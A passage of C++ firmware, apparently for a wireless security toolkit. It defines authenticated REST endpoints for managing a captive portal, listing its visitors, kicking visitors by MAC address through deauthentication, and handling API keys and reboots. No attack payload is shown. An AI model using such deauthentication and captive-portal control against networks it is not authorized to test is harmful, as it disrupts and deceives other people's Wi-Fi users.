        doc["reconnect_required"] = true;
        String json;
        serializeJson(doc, json);
        sendJson(request, 202, json);
    });

    _apiServer->on("/api/v1/portal/operator/register", HTTP_POST,
                   [this](AsyncWebServerRequest* request) {
        if (!authorizeRequest(request)) return;
        if (!portal.isRunning()) {
            sendApiError(request, 409, "portal_not_running");
            return;
        }
        const bool registered = portal.registerOperatorFromRequest(request);
        JsonDocument doc;
        doc["ok"] = registered;
        if (registered) {
            doc["state"] = "registered";
            portal.appendVisitorStatus(doc);
            String json;
            serializeJson(doc, json);
            sendJson(request, 200, json);
        } else {
            sendApiError(request, 400, "operator_registration_failed");
        }
    });

    _apiServer->on("/api/v1/portal/visitors", HTTP_GET,
                   [this](AsyncWebServerRequest* request) {
        if (!authorizeRequest(request)) return;
        if (!portal.isRunning()) {
            sendApiError(request, 409, "portal_not_running");
            return;
        }
        JsonDocument doc;
        doc["ok"] = true;
        doc["portal_running"] = true;
        portal.appendVisitorStatus(doc);
        JsonArray visitors = doc["visitors"].to<JsonArray>();
        portal.appendVisitors(visitors);
        String json;
        serializeJson(doc, json);
        sendJson(request, 200, json);
    });

    _apiServer->on("/api/v1/portal/visitors/kick", HTTP_POST,
                   [this](AsyncWebServerRequest* request) {
        if (!authorizeRequest(request)) return;
        if (!portal.isRunning()) {
            sendApiError(request, 409, "portal_not_running");
            return;
        }
        const AsyncWebParameter* macParam = request->getParam("mac");
        const String mac = macParam ? macParam->value() : String();
        if (mac.isEmpty()) {
            sendApiError(request, 400, "invalid_mac");
            return;
        }
        String result;
        const bool ok = portal.kickVisitor(mac.c_str(), "manual", result);
        JsonDocument doc;
        doc["ok"] = ok;
        doc["state"] = result;
        doc["mac"] = mac;
        portal.appendVisitorStatus(doc);
        String json;
        serializeJson(doc, json);
        int code = 200;
        if (!ok) {
            if (result == "operator_protected") code = 403;
            else if (result == "deauth_failed") code = 500;
            else code = 400;
        }
        sendJson(request, code, json);
    });
#endif

    _apiServer->on("/api/v1/network/stop", HTTP_POST, [this](AsyncWebServerRequest* request) {
        if (!authorizeRequest(request)) return;
        _apiStopRequested = true;
        _apiStopRequestedAtMs = millis();
        JsonDocument doc;
        doc["ok"] = true;
        doc["stopping"] = true;
        doc["msg"] = "web mode stopping; network will disconnect";
        String json;
        serializeJson(doc, json);
        sendJson(request, 202, json);
    });

    _apiServer->on("/api/v1/device/reboot", HTTP_POST,
                   [this](AsyncWebServerRequest* request) {
        if (!authorizeRequest(request)) return;
        if (portal.isRunning() || _captureActive || _pendingCaptureStart ||
            _pendingPortalAction != PendingPortalAction::None ||
            _remoteScanRequested || _remoteScanRunning) {
            sendApiError(request, 409, "device_busy");
            return;
        }
        _rebootRequested = true;
        _rebootAtMs = millis() + 1000U;
        JsonDocument doc;
        doc["ok"] = true;
        doc["rebooting"] = true;
        doc["reconnect_required"] = true;
        String json;
        serializeJson(doc, json);
        sendJson(request, 202, json);
    });

    // Unknown /api/ paths are handled by PortalManager's shared catch-all so
    // they remain JSON and never enter the captive portal redirect flow.
}

bool NetworkModeManager::rotateApiKey(String& tokenOut, String& keyIdOut,
                                      String& error) {
    const String token = randomHex(32);
    const String keyId = randomHex(8);
    if (!saveApiKey(token.c_str(), keyId.c_str())) {
        error = "api_key_save_failed";
        return false;
    }
    tokenOut = token;
    keyIdOut = keyId;
    if (_running) ensureApiServer();
    return true;
}

bool NetworkModeManager::clearApiKey() {
    Preferences prefs;
    if (!prefs.begin(NVS_NAMESPACE, false)) return false;
    prefs.remove("net_api_hash");
    prefs.remove("net_api_key_id");
    prefs.end();
    _apiKeyConfigured = false;
    _apiKeyId[0] = '\0';
    memset(_apiKeyHash, 0, sizeof(_apiKeyHash));
    return true;
}
#endif  // NRSUITE_ENABLE_NETWORK_MODE
